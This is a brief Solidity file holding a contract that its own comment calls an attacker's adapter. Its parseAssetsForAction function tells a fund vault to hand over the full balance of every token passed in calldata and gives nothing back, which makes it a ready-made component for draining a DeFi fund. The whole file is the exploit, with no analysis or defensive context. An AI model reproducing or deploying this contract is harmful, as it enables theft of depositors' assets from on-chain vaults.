// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IT{function balanceOf(address) external view returns(uint256);}
// an adapter of the attacker's: asks the fund to hand over the listed tokens and gives nothing back
contract Z{ function parseAssetsForAction(address vault,bytes4,bytes calldata d) external view returns(uint8,address[] memory a,uint256[] memory n,address[] memory i,uint256[] memory m){ a=abi.decode(d,(address[])); n=new uint256[](a.length); for(uint k;k<a.length;k++) n[k]=IT(a[k]).balanceOf(vault); return (2,a,n,i,m); }
 fallback() external payable{} }
